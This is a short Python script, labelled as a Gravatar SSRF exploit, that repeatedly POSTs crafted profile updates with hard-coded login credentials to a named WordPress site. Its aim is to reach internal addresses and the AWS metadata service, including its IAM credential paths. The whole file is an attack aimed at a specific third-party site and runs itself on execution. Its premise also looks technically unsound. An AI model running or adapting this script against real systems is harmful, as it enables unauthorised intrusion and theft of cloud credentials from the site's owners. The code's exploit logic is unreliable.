import hashlib
import requests
import time

def gravatar_ssrf():
    """Exploit Gravatar for SSRF"""
    
    # Target internal services
    internal_hosts = [
        'localhost',
        '127.0.0.1',
        '10.0.0.1',
        '172.16.0.1',
        '192.168.1.1',
        '169.254.169.254'  # AWS metadata
    ]
    
    # AWS metadata paths
    aws_metadata_paths = [
        '/latest/meta-data/',
        '/latest/user-data/',
        '/latest/meta-data/iam/security-credentials/',
        '/latest/meta-data/local-ipv4',
        '/latest/meta-data/public-ipv4'
    ]
    
    for host in internal_hosts:
        for path in aws_metadata_paths:
            # Create email that will trigger SSRF
            test_email = f"test@{host}{path}"
            email_hash = hashlib.md5(test_email.encode()).hexdigest()
            
            # Use WordPress user profile update
            profile_data = {
                'email': test_email,
                'display_name': 'SSRF Test',
                'avatar_url': f'https://secure.gravatar.com/avatar/{email_hash}'
            }
            
            try:
                # Attempt to trigger SSRF through user profile update
                response = requests.post(
                    "https://www.tysons.co.ke/properties/wp-json/wp/v2/users/1",
                    auth=('esanya', 'password'),
                    json=profile_data,
                    timeout=5
                )
                
                if response.status_code == 200:
                    # Check if we got metadata back
                    if 'instance-id' in response.text or 'ami-id' in response.text:
                        print(f"[!] SSRF SUCCESS! AWS metadata accessible")
                        print(f"    Response: {response.text[:200]}")
                        return response.text
            except:
                pass
    
    return None

# Execute SSRF
gravatar_ssrf()
